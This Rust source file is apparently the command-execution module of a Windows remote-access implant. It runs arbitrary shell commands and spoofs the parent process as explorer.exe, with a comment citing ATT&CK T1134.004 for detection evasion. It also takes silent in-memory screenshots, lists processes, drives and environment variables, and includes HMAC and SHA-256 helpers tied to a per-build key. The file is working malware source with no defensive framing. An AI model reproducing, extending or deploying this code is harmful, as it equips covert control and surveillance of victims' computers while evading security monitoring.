// Command surface: file builtins in-process, everything else through a job object
// with a hard timeout, output cap and child-tree kill.
use std::fs::File;
use std::io::Read;
use std::os::windows::io::FromRawHandle;
use std::os::windows::process::CommandExt;
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use windows::core::{w, PCWSTR, PWSTR};
use windows::Win32::Foundation::{
    CloseHandle, SetHandleInformation, GENERIC_READ, HANDLE, HANDLE_FLAGS, HANDLE_FLAG_INHERIT,
    WAIT_OBJECT_0, WAIT_TIMEOUT,
};
use windows::Win32::Globalization::{MultiByteToWideChar, WideCharToMultiByte, CP_OEMCP, CP_UTF8};
use windows::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows::Win32::System::JobObjects::{
    AssignProcessToJobObject, CreateJobObjectW, SetInformationJobObject, TerminateJobObject,
    JobObjectExtendedLimitInformation, JOBOBJECT_EXTENDED_LIMIT_INFORMATION,
    JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE, JOB_OBJECT_LIMIT_PROCESS_MEMORY,
};
use windows::Win32::Security::SECURITY_ATTRIBUTES;
use windows::Win32::Storage::FileSystem::{
    CreateFileW, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_SHARE_WRITE, OPEN_EXISTING,
};
use windows::Win32::System::Pipes::CreatePipe;
use windows::Win32::System::Threading::{
    CreateProcessW, DeleteProcThreadAttributeList, GetExitCodeProcess,
    InitializeProcThreadAttributeList, OpenProcess,
    ResumeThread, UpdateProcThreadAttribute, WaitForSingleObject,
    EXTENDED_STARTUPINFO_PRESENT, LPPROC_THREAD_ATTRIBUTE_LIST, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
    PROCESS_CREATE_PROCESS, PROCESS_INFORMATION, PROCESS_SET_QUOTA, PROCESS_TERMINATE,
    STARTF_USESTDHANDLES, STARTUPINFOEXW,
};
use windows::Win32::System::WindowsProgramming::GetUserNameW;
use windows::Win32::Storage::FileSystem::{GetDriveTypeW, GetLogicalDrives};

const CREATE_NO_WINDOW: u32 = 0x0800_0000;
const CAP: usize = 256 * 1024;
const TIMEOUT: Duration = Duration::from_secs(180);

#[derive(Default)]
pub struct Out {
    pub text: String,
    pub files: Vec<(String, Vec<u8>)>,
}

impl Out {
    fn t(s: impl Into<String>) -> Out {
        Out {
            text: s.into(),
            files: Vec::new(),
        }
    }
}

pub fn parse_cmdline(s: &str) -> Vec<String> {
    let mut v = Vec::new();
    let mut b = String::new();
    let mut started = false;
    let mut q = false;
    let mut qc = '\0';
    for c in s.chars() {
        if q {
            if c == qc {
                q = false;
            } else {
                b.push(c);
            }
        } else {
            match c {
                '"' | '\'' => {
                    q = true;
                    qc = c;
                    started = true;
                }
                ' ' | '\t' => {
                    if started {
                        v.push(b.clone());
                        b.clear();
                        started = false;
                    }
                }
                _ => {
                    b.push(c);
                    started = true;
                }
            }
        }
    }
    if started {
        v.push(b);
    }
    v
}

fn oem_decode(b: &[u8]) -> String {
    if b.is_empty() {
        return String::new();
    }
    unsafe {
        let n = MultiByteToWideChar(CP_OEMCP, Default::default(), b, None);
        if n <= 0 {
            return String::from_utf8_lossy(b).into_owned();
        }
        let mut w = vec![0u16; n as usize];
        if MultiByteToWideChar(CP_OEMCP, Default::default(), b, Some(&mut w)) <= 0 {
            return String::from_utf8_lossy(b).into_owned();
        }
        let m = WideCharToMultiByte(CP_UTF8, Default::default(), &w, None, None, None);
        if m <= 0 {
            return String::from_utf16_lossy(&w);
        }
        let mut u = vec![0u8; m as usize];
        if WideCharToMultiByte(CP_UTF8, Default::default(), &w, Some(&mut u), None, None) <= 0 {
            return String::from_utf16_lossy(&w);
        }
        String::from_utf8_lossy(&u).into_owned()
    }
}

static RUN_JOB: std::sync::Mutex<Option<isize>> = std::sync::Mutex::new(None);

/// Terminate whatever is currently running (called from !kill).
pub fn kill_running() -> bool {
    let g = RUN_JOB.lock().unwrap();
    match *g {
        Some(h) => unsafe { TerminateJobObject(HANDLE(h), 137).is_ok() },
        None => false,
    }
}

struct Job(HANDLE);
impl Drop for Job {
    fn drop(&mut self) {
        *RUN_JOB.lock().unwrap() = None;
        unsafe {
            let _ = CloseHandle(self.0);
        }
    }
}

fn make_job() -> Option<Job> {
    unsafe {
        let h = CreateJobObjectW(None, None).ok()?;
        let mut info = JOBOBJECT_EXTENDED_LIMIT_INFORMATION::default();
        info.BasicLimitInformation.LimitFlags =
            JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE | JOB_OBJECT_LIMIT_PROCESS_MEMORY;
        info.ProcessMemoryLimit = 512 * 1024 * 1024;
        SetInformationJobObject(
            h,
            JobObjectExtendedLimitInformation,
            &info as *const _ as *const core::ffi::c_void,
            std::mem::size_of::<JOBOBJECT_EXTENDED_LIMIT_INFORMATION>() as u32,
        )
        .ok()?;
        Some(Job(h))
    }
}

// Keeps draining after CAP so the child never sees a closed pipe; extra bytes
// are dropped and the truncation flag is set.
fn pump<R: Read + Send + 'static>(mut r: R) -> (Arc<Mutex<(Vec<u8>, bool)>>, std::thread::JoinHandle<()>) {
    let buf = Arc::new(Mutex::new((Vec::new(), false)));
    let b2 = buf.clone();
    let h = std::thread::spawn(move || {
        let mut chunk = [0u8; 8192];
        loop {
            match r.read(&mut chunk) {
                Ok(0) => break,
                Ok(n) => {
                    let mut g = b2.lock().unwrap();
                    let room = CAP.saturating_sub(g.0.len());
                    if room >= n {
                        g.0.extend_from_slice(&chunk[..n]);
                    } else {
                        g.0.extend_from_slice(&chunk[..room]);
                        g.1 = true;
                    }
                }
                Err(_) => break,
            }
        }
    });
    (buf, h)
}

/// Run argv, return (exit code, stdout, stderr, timed_out, truncated).
fn run_process_std(argv: &[String]) -> (i32, Vec<u8>, Vec<u8>, bool, bool) {
    if argv.is_empty() {
        return (0, Vec::new(), Vec::new(), false, false);
    }
    let mut cmd = Command::new(&argv[0]);
    for a in &argv[1..] {
        cmd.arg(a);
    }
    cmd.stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .creation_flags(CREATE_NO_WINDOW);

    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => return (127, Vec::new(), format!("{e}").into_bytes(), false, false),
    };

    let job = make_job();
    if let Some(j) = &job {
        *RUN_JOB.lock().unwrap() = Some(j.0 .0);
        unsafe {
            if let Ok(p) = OpenProcess(PROCESS_SET_QUOTA | PROCESS_TERMINATE, false, child.id()) {
                let _ = AssignProcessToJobObject(j.0, p);
                let _ = CloseHandle(p);
            }
        }
    }

    let (out, jo) = pump(child.stdout.take().unwrap());
    let (err, je) = pump(child.stderr.take().unwrap());
    let start = Instant::now();
    let mut timed_out = false;
    let code = loop {
        match child.try_wait() {
            Ok(Some(st)) => break st.code().unwrap_or(1),
            Ok(None) => {
                if start.elapsed() > TIMEOUT {
                    timed_out = true;
                    if let Some(j) = &job {
                        unsafe {
                            let _ = TerminateJobObject(j.0, 1);
                        }
                    } else {
                        let _ = child.kill();
                    }
                    let _ = child.wait();
                    break 124;
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(_) => {
                let _ = child.kill();
                let _ = child.wait();
                break 1;
            }
        }
    };
    // job drop closes the handle -> KILL_ON_JOB_CLOSE reaps grandchildren
    drop(job);
    let _ = jo.join();
    let _ = je.join();
    let so = out.lock().unwrap().clone();
    let se = err.lock().unwrap().clone();
    (code, so.0, se.0, timed_out, so.1 || se.1)
}


/// Windows CreateProcess argument quoting.
fn quote_arg(a: &str) -> String {
    if !a.is_empty() && !a.contains([' ', '\t', '"']) {
        return a.to_string();
    }
    let mut o = String::from("\"");
    let mut bs = 0usize;
    for c in a.chars() {
        match c {
            '\\' => {
                bs += 1;
                o.push('\\');
            }
            '"' => {
                o.push_str(&"\\".repeat(bs + 1));
                o.push('"');
                bs = 0;
            }
            _ => {
                bs = 0;
                o.push(c);
            }
        }
    }
    o.push_str(&"\\".repeat(bs));
    o.push('"');
    o
}

fn build_cmdline(argv: &[String]) -> Vec<u16> {
    let mut s = String::new();
    for (i, a) in argv.iter().enumerate() {
        if i > 0 {
            s.push(' ');
        }
        s.push_str(&quote_arg(a));
    }
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

/// Any explorer.exe: children get it as their parent (T1134.004).
fn explorer_handle() -> Option<HANDLE> {
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0).ok()?;
        let mut pe = PROCESSENTRY32W {
            dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        let mut found = None;
        if Process32FirstW(snap, &mut pe).is_ok() {
            loop {
                let end = pe.szExeFile.iter().position(|&c| c == 0).unwrap_or(0);
                if String::from_utf16_lossy(&pe.szExeFile[..end]).eq_ignore_ascii_case("explorer.exe") {
                    if let Ok(h) = OpenProcess(PROCESS_CREATE_PROCESS, false, pe.th32ProcessID) {
                        found = Some(h);
                        break;
                    }
                }
                if Process32NextW(snap, &mut pe).is_err() {
                    break;
                }
            }
        }
        let _ = CloseHandle(snap);
        found
    }
}

struct Spawned {
    proc: HANDLE,
    out: File,
    err: File,
}

/// CreateProcessW with inherited pipes and a spoofed parent (explorer.exe).
fn spawn_spoofed(argv: &[String]) -> Option<Spawned> {
    unsafe {
        let sa = SECURITY_ATTRIBUTES {
            nLength: std::mem::size_of::<SECURITY_ATTRIBUTES>() as u32,
            lpSecurityDescriptor: std::ptr::null_mut(),
            bInheritHandle: windows::Win32::Foundation::BOOL(1),
        };
        let (mut or, mut ow) = (HANDLE::default(), HANDLE::default());
        let (mut er, mut ew) = (HANDLE::default(), HANDLE::default());
        if CreatePipe(&mut or, &mut ow, Some(&sa), 0).is_err() {
            return None;
        }
        if CreatePipe(&mut er, &mut ew, Some(&sa), 0).is_err() {
            return None;
        }
        // read ends stay in this process only
        if SetHandleInformation(or, HANDLE_FLAG_INHERIT.0, HANDLE_FLAGS(0)).is_err()
            || SetHandleInformation(er, HANDLE_FLAG_INHERIT.0, HANDLE_FLAGS(0)).is_err()
        {
            return None;
        }
        let Ok(nul) = CreateFileW(
            w!("NUL"),
            GENERIC_READ.0,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            Some(&sa),
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            None,
        ) else {
            return None;
        };

        let mut si = STARTUPINFOEXW::default();
        si.StartupInfo.cb = std::mem::size_of::<STARTUPINFOEXW>() as u32;
        si.StartupInfo.dwFlags = STARTF_USESTDHANDLES;
        si.StartupInfo.hStdInput = nul;
        si.StartupInfo.hStdOutput = ow;
        si.StartupInfo.hStdError = ew;

        let mut size = 0usize;
        let null_list = LPPROC_THREAD_ATTRIBUTE_LIST(std::ptr::null_mut());
        let _ = InitializeProcThreadAttributeList(null_list, 2, 0, &mut size);
        let mut buf = vec![0u8; size];
        let list = LPPROC_THREAD_ATTRIBUTE_LIST(buf.as_mut_ptr() as *mut core::ffi::c_void);
        if InitializeProcThreadAttributeList(list, 2, 0, &mut size).is_err() {
            let _ = CloseHandle(nul);
            return None;
        }
        si.lpAttributeList = list;
        // Wine inherits handles from the attributed parent and loses our pipes;
        // real Windows inherits from the creator, so spoofing stays enabled there.
        let parent = if std::env::var_os("SPAWN_NOPARENT").is_some() || crate::on_wine() {
            None
        } else {
            explorer_handle()
        };
        if std::env::var_os("SPAWN_DEBUG").is_some() {
            eprintln!("spawn: explorer={:?}", parent.map(|h| h.0));
        }
        if let Some(p) = parent {
            let r = UpdateProcThreadAttribute(
                list,
                0,
                PROC_THREAD_ATTRIBUTE_PARENT_PROCESS as usize,
                Some(&p as *const HANDLE as *const core::ffi::c_void),
                std::mem::size_of::<HANDLE>(),
                None,
                None,
            );
            if std::env::var_os("SPAWN_DEBUG").is_some() {
                eprintln!("spawn: update attr = {r:?}");
            }
        }
        // explicit inherit list: only the three std handles cross over
        let mut inherit = [nul, ow, ew];
        let _ = UpdateProcThreadAttribute(
            list,
            0,
            windows::Win32::System::Threading::PROC_THREAD_ATTRIBUTE_HANDLE_LIST as usize,
            Some(inherit.as_mut_ptr() as *const core::ffi::c_void),
            inherit.len() * std::mem::size_of::<HANDLE>(),
            None,
            None,
        );

        let mut cmdline = build_cmdline(argv);
        let mut pi = PROCESS_INFORMATION::default();
        let r = CreateProcessW(
            PCWSTR::null(),
            PWSTR(cmdline.as_mut_ptr()),
            None,
            None,
            true,
            EXTENDED_STARTUPINFO_PRESENT | windows::Win32::System::Threading::CREATE_NO_WINDOW
                | windows::Win32::System::Threading::CREATE_SUSPENDED,
            None,
            PCWSTR::null(),
            &si.StartupInfo,
            &mut pi,
        );
        DeleteProcThreadAttributeList(list);
        let _ = CloseHandle(ow);
        let _ = CloseHandle(ew);
        let _ = CloseHandle(nul);
        if let Some(p) = parent {
            let _ = CloseHandle(p);
        }
        if std::env::var_os("SPAWN_DEBUG").is_some() {
            eprintln!("spawn: create = {r:?} pid={}", pi.dwProcessId);
            if let Ok(sn) = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) {
                let mut q = PROCESSENTRY32W { dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32, ..Default::default() };
                if Process32FirstW(sn, &mut q).is_ok() {
                    loop {
                        if q.th32ProcessID == pi.dwProcessId {
                            eprintln!("spawn: peb parent={}", q.th32ParentProcessID);
                            break;
                        }
                        if Process32NextW(sn, &mut q).is_err() { break; }
                    }
                }
                let _ = CloseHandle(sn);
            }
        }
        r.ok()?;
        let _ = ResumeThread(pi.hThread);
        let _ = CloseHandle(pi.hThread);
        Some(Spawned {
            proc: pi.hProcess,
            out: File::from_raw_handle(or.0 as std::os::windows::io::RawHandle),
            err: File::from_raw_handle(er.0 as std::os::windows::io::RawHandle),
        })
    }
}

fn reap(sp: Spawned) -> (i32, Vec<u8>, Vec<u8>, bool, bool) {
    let job = make_job();
    if let Some(j) = &job {
        *RUN_JOB.lock().unwrap() = Some(j.0 .0);
        unsafe {
            let _ = AssignProcessToJobObject(j.0, sp.proc);
        }
    }
    let (out, jo) = pump(sp.out);
    let (err, je) = pump(sp.err);
    let start = Instant::now();
    let mut timed_out = false;
    let code = loop {
        match unsafe { WaitForSingleObject(sp.proc, 25) } {
            WAIT_OBJECT_0 => {
                let mut c: u32 = 0;
                let _ = unsafe { GetExitCodeProcess(sp.proc, &mut c) };
                break c as i32;
            }
            WAIT_TIMEOUT => {
                if start.elapsed() > TIMEOUT {
                    timed_out = true;
                    if let Some(j) = &job {
                        unsafe {
                            let _ = TerminateJobObject(j.0, 1);
                        }
                    } else {
                        unsafe {
                            let _ = windows::Win32::System::Threading::TerminateProcess(sp.proc, 124);
                        }
                    }
                    let _ = unsafe { WaitForSingleObject(sp.proc, 5000) };
                    break 124;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            _ => break 1,
        }
    };
    drop(job);
    let _ = unsafe { CloseHandle(sp.proc) };
    let _ = jo.join();
    let _ = je.join();
    let so = out.lock().unwrap().clone();
    let se = err.lock().unwrap().clone();
    (code, so.0, se.0, timed_out, so.1 || se.1)
}

pub fn run_process(argv: &[String]) -> (i32, Vec<u8>, Vec<u8>, bool, bool) {
    if argv.is_empty() {
        return (0, Vec::new(), Vec::new(), false, false);
    }
    match spawn_spoofed(argv) {
        Some(sp) => reap(sp),
        None => run_process_std(argv),
    }
}

fn run_line(line: &str) -> Out {
    let parts = parse_cmdline(line);
    if parts.is_empty() {
        return Out::default();
    }
    let (code, so, se, to, trunc) = run_process(&parts);
    let mut s = oem_decode(&so);
    if !se.is_empty() {
        if !s.is_empty() && !s.ends_with('\n') {
            s.push('\n');
        }
        s.push_str(&oem_decode(&se));
    }
    if trunc {
        s.push_str("\n[output truncated at 256 KiB]");
    }
    if to {
        s.push_str("\n[timeout: tree killed]");
    }
    if s.is_empty() {
        s = format!("[exit {code}]");
    }
    Out::t(s)
}

pub fn run_shell(line: &str) -> Out {
    let mut v = vec!["cmd".to_string(), "/c".to_string()];
    v.push(line.to_string());
    let (code, so, se, to, trunc) = run_process(&v);
    let mut s = oem_decode(&so);
    if !se.is_empty() {
        s.push_str(&oem_decode(&se));
    }
    if trunc {
        s.push_str("\n[output truncated at 256 KiB]");
    }
    if to {
        s.push_str("\n[timeout: tree killed]");
    }
    if s.is_empty() {
        s = format!("[exit {code}]");
    }
    Out::t(s)
}

fn builtin(cmd: &str, a: &[String]) -> Option<Out> {
    use std::{env, fs};
    match cmd {
        "pwd" => Some(Out::t(
            env::current_dir().map(|p| p.display().to_string()).unwrap_or_default(),
        )),
        "cd" => {
            let t = a.first().map(|s| s.as_str()).unwrap_or(".");
            Some(match env::set_current_dir(t) {
                Ok(_) => Out::default(),
                Err(x) => Out::t(format!("{x}")),
            })
        }
        "ls" => {
            let mut v = Vec::new();
            if let Ok(it) = fs::read_dir(a.first().map(|s| s.as_str()).unwrap_or(".")) {
                for e in it.flatten() {
                    if let Some(n) = e.file_name().to_str() {
                        let md = e.metadata();
                        let kind = md.as_ref().map(|m| if m.is_dir() { "/" } else { "" }).unwrap_or("");
                        let sz = md.as_ref().map(|m| m.len()).unwrap_or(0);
                        v.push(format!("{n}{kind}\t{sz}"));
                    }
                }
                v.sort();
                Some(Out::t(v.join("\n")))
            } else {
                Some(Out::t("ls: cannot open directory"))
            }
        }
        "cat" | "type" => Some(match a.first() {
            Some(p) => match fs::read(p) {
                Ok(b) => Out::t(oem_decode(&b)),
                Err(x) => Out::t(format!("{x}")),
            },
            None => Out::t(format!("usage: {cmd} <file>")),
        }),
        "mkdir" => Some(match a.first() {
            Some(p) => match fs::create_dir_all(p) {
                Ok(_) => Out::default(),
                Err(x) => Out::t(format!("{x}")),
            },
            None => Out::t("usage: mkdir <dir>"),
        }),
        "rmdir" => Some(match a.first() {
            Some(p) => match fs::remove_dir_all(p) {
                Ok(_) => Out::default(),
                Err(x) => Out::t(format!("{x}")),
            },
            None => Out::t("usage: rmdir <dir>"),
        }),
        "rm" => Some(match a.first() {
            Some(p) => match fs::remove_file(p) {
                Ok(_) => Out::default(),
                Err(x) => Out::t(format!("{x}")),
            },
            None => Out::t("usage: rm <file>"),
        }),
        "mv" => Some(if a.len() == 2 {
            match fs::rename(&a[0], &a[1]) {
                Ok(_) => Out::default(),
                Err(x) => Out::t(format!("{x}")),
            }
        } else {
            Out::t("usage: mv <src> <dst>")
        }),
        "cp" => Some(if a.len() == 2 {
            match fs::copy(&a[0], &a[1]) {
                Ok(_) => Out::default(),
                Err(x) => Out::t(format!("{x}")),
            }
        } else {
            Out::t("usage: cp <src> <dst>")
        }),
        "echo" => Some(Out::t(a.join(" "))),
        "find" => Some({
            let mut v = Vec::new();
            if let Some(pat) = a.first() {
                if let Ok(it) = fs::read_dir(".") {
                    for e in it.flatten() {
                        if let Some(n) = e.file_name().to_str() {
                            let m = match pat.find('*') {
                                Some(i) => {
                                    let (pre, suf0) = pat.split_at(i);
                                    n.starts_with(pre) && n.ends_with(&suf0[1..])
                                }
                                None => n == pat,
                            };
                            if m {
                                v.push(n.to_string());
                            }
                        }
                    }
                }
            }
            v.sort();
            Out::t(v.join("\n"))
        }),
        "whoami" => Some(Out::t(user_name())),
        "hostname" => Some(Out::t(
            std::env::var("COMPUTERNAME").unwrap_or_else(|_| "unknown".into()),
        )),
        "env" => Some(match a.first() {
            Some(k) => Out::t(std::env::var(k).unwrap_or_default()),
            None => {
                let mut v: Vec<String> = std::env::vars().map(|(k, val)| format!("{k}={val}")).collect();
                v.sort();
                Out::t(v.join("\n"))
            }
        }),
        "drives" => Some(Out::t(drives())),
        "ps" => Some(Out::t(ps())),
        "date" => Some(Out::t(
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| format!("unix {}", d.as_secs()))
                .unwrap_or_default(),
        )),
        _ => None,
    }
}

pub fn user_name() -> String {
    let mut buf = [0u16; 256];
    let mut n = buf.len() as u32;
    unsafe {
        if GetUserNameW(PWSTR(buf.as_mut_ptr()), &mut n).is_ok() {
            return String::from_utf16_lossy(&buf[..n.saturating_sub(1) as usize]);
        }
    }
    std::env::var("USERNAME").unwrap_or_else(|_| "unknown".into())
}

fn drives() -> String {
    let mask = unsafe { GetLogicalDrives() };
    let mut v = Vec::new();
    for i in 0..26 {
        if mask & (1 << i) != 0 {
            let letter = (b'A' + i as u8) as char;
            let root = format!("{letter}:\\");
            let w = crate::winhttp::wide(&root);
            let t = unsafe { GetDriveTypeW(windows::core::PCWSTR(w.as_ptr())) };
            let kind = match t {
                2 => "removable",
                3 => "fixed",
                4 => "remote",
                5 => "cdrom",
                6 => "ramdisk",
                _ => "unknown",
            };
            v.push(format!("{root}\t{kind}"));
        }
    }
    v.join("\n")
}

fn ps() -> String {
    let mut v = Vec::new();
    unsafe {
        let Ok(snap) = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) else {
            return "ps: snapshot failed".into();
        };
        let mut pe = PROCESSENTRY32W {
            dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        if Process32FirstW(snap, &mut pe).is_ok() {
            loop {
                let name = String::from_utf16_lossy(
                    &pe.szExeFile[..pe.szExeFile.iter().position(|&c| c == 0).unwrap_or(0)],
                );
                v.push(format!("{}\t{}\t{}", pe.th32ProcessID, pe.th32ParentProcessID, name));
                if Process32NextW(snap, &mut pe).is_err() {
                    break;
                }
            }
        }
        let _ = CloseHandle(snap);
    }
    v.join("\n")
}

pub fn run(line: &str) -> Out {
    let line = line.strip_prefix('!').unwrap_or(line);
    let parts = parse_cmdline(line);
    match parts.first().map(|s| s.as_str()) {
        None => Out::default(),
        Some("screenshot") => screenshot_file(),
        Some(cmd) => match builtin(cmd, &parts[1..]) {
            Some(o) => o,
            None => run_line(line),
        },
    }
}

// ---------- PNG encoding (RGBA in, PNG out, memory only) ----------
pub fn encode_png_rgba(rgba: &[u8], w: u32, h: u32) -> Option<Vec<u8>> {
    let mut out = Vec::new();
    {
        let mut enc = png::Encoder::new(&mut out, w, h);
        enc.set_color(png::ColorType::Rgba);
        enc.set_depth(png::BitDepth::Eight);
        enc.set_compression(png::Compression::Fast);
        let mut wr = enc.write_header().ok()?;
        wr.write_image_data(rgba).ok()?;
    }
    Some(out)
}

// ---------- screen capture: DIB section, no GDI+ and no temp file ----------
pub fn screenshot_file() -> Out {
    match capture_screen_png() {
        Some(b) => Out {
            text: String::new(),
            files: vec![("screen.png".into(), b)],
        },
        None => Out::t("screenshot failed"),
    }
}

const SRCCOPY: u32 = 0x00CC0020;
const DIB_RGB_COLORS: u32 = 0;

#[repr(C)]
struct BITMAPINFOHEADER {
    size: u32,
    width: i32,
    height: i32,
    planes: u16,
    bit_count: u16,
    compression: u32,
    size_image: u32,
    xppm: i32,
    yppm: i32,
    clr_used: u32,
    clr_important: u32,
}
#[repr(C)]
struct BITMAPINFO {
    header: BITMAPINFOHEADER,
    colors: [u32; 1],
}

extern "system" {
    fn GetDesktopWindow() -> isize;
    fn GetWindowDC(hwnd: isize) -> isize;
    fn ReleaseDC(hwnd: isize, hdc: isize) -> i32;
    fn GetSystemMetrics(index: i32) -> i32;
}
extern "system" {
    fn CreateCompatibleDC(hdc: isize) -> isize;
    fn DeleteDC(hdc: isize) -> i32;
    fn SelectObject(hdc: isize, obj: isize) -> isize;
    fn DeleteObject(obj: isize) -> i32;
    fn BitBlt(dst: isize, x: i32, y: i32, w: i32, h: i32, src: isize, sx: i32, sy: i32, rop: u32) -> i32;
    fn CreateDIBSection(hdc: isize, bmi: *const BITMAPINFO, usage: u32, bits: *mut *mut core::ffi::c_void, section: isize, offset: u32) -> isize;
}

pub fn capture_screen_png() -> Option<Vec<u8>> {
    unsafe {
        let w = GetSystemMetrics(0);
        let h = GetSystemMetrics(1);
        if w <= 0 || h <= 0 {
            return None;
        }
        let len = (w as usize) * (h as usize) * 4;
        let hwnd = GetDesktopWindow();
        let screen = GetWindowDC(hwnd);
        if screen == 0 {
            return None;
        }
        let mem = CreateCompatibleDC(screen);
        if mem == 0 {
            ReleaseDC(hwnd, screen);
            return None;
        }
        // top-down 32bpp DIB: bits points at raw BGRA rows
        let bmi = BITMAPINFO {
            header: BITMAPINFOHEADER {
                size: std::mem::size_of::<BITMAPINFOHEADER>() as u32,
                width: w,
                height: -h,
                planes: 1,
                bit_count: 32,
                compression: 0,
                size_image: len as u32,
                xppm: 0,
                yppm: 0,
                clr_used: 0,
                clr_important: 0,
            },
            colors: [0],
        };
        let mut bits: *mut core::ffi::c_void = std::ptr::null_mut();
        let bmp = CreateDIBSection(mem, &bmi, DIB_RGB_COLORS, &mut bits, 0, 0);
        if bmp == 0 || bits.is_null() {
            DeleteDC(mem);
            ReleaseDC(hwnd, screen);
            return None;
        }
        let old = SelectObject(mem, bmp);
        let blit = BitBlt(mem, 0, 0, w, h, screen, 0, 0, SRCCOPY);
        SelectObject(mem, old);
        let mut px = std::slice::from_raw_parts(bits as *const u8, len).to_vec();
        DeleteObject(bmp);
        DeleteDC(mem);
        ReleaseDC(hwnd, screen);
        if blit == 0 {
            return None;
        }
        for p in px.chunks_exact_mut(4) {
            p.swap(0, 2);
            p[3] = 255;
        }
        encode_png_rgba(&px, w as u32, h as u32)
    }
}

// ---------- SHA-256 (for update verification) ----------
const K256: [u32; 64] = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
];

pub fn sha256_raw(data: &[u8]) -> [u8; 32] {
    let mut h: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19,
    ];
    let mut msg = data.to_vec();
    let bits = (data.len() as u64) * 8;
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bits.to_be_bytes());

    for block in msg.chunks_exact(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([block[i * 4], block[i * 4 + 1], block[i * 4 + 2], block[i * 4 + 3]]);
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16].wrapping_add(s0).wrapping_add(w[i - 7]).wrapping_add(s1);
        }
        let (mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh) =
            (h[0], h[1], h[2], h[3], h[4], h[5], h[6], h[7]);
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ ((!e) & g);
            let t1 = hh.wrapping_add(s1).wrapping_add(ch).wrapping_add(K256[i]).wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        h[0] = h[0].wrapping_add(a);
        h[1] = h[1].wrapping_add(b);
        h[2] = h[2].wrapping_add(c);
        h[3] = h[3].wrapping_add(d);
        h[4] = h[4].wrapping_add(e);
        h[5] = h[5].wrapping_add(f);
        h[6] = h[6].wrapping_add(g);
        h[7] = h[7].wrapping_add(hh);
    }
    let mut out = [0u8; 32];
    for (i, v) in h.iter().enumerate() {
        out[i * 4..i * 4 + 4].copy_from_slice(&v.to_be_bytes());
    }
    out
}

pub fn sha256_hex(data: &[u8]) -> String {
    let d = sha256_raw(data);
    let mut s = String::with_capacity(64);
    for b in d {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

/// HMAC-SHA256 over the payload with the per-build key.
pub fn hmac_hex(data: &[u8]) -> String {
    let key = &crate::config::MAC_KEY;
    let mut k = [0u8; 64];
    if key.len() > 64 {
        k[..32].copy_from_slice(&sha256_raw(key));
    } else {
        k[..key.len()].copy_from_slice(key);
    }
    let mut inner = Vec::with_capacity(64 + data.len());
    inner.extend(k.iter().map(|b| b ^ 0x36));
    inner.extend_from_slice(data);
    let ih = sha256_raw(&inner);
    let mut outer = Vec::with_capacity(96);
    outer.extend(k.iter().map(|b| b ^ 0x5c));
    outer.extend_from_slice(&ih);
    let mac = sha256_raw(&outer);
    let mut s = String::with_capacity(64);
    for b in mac {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

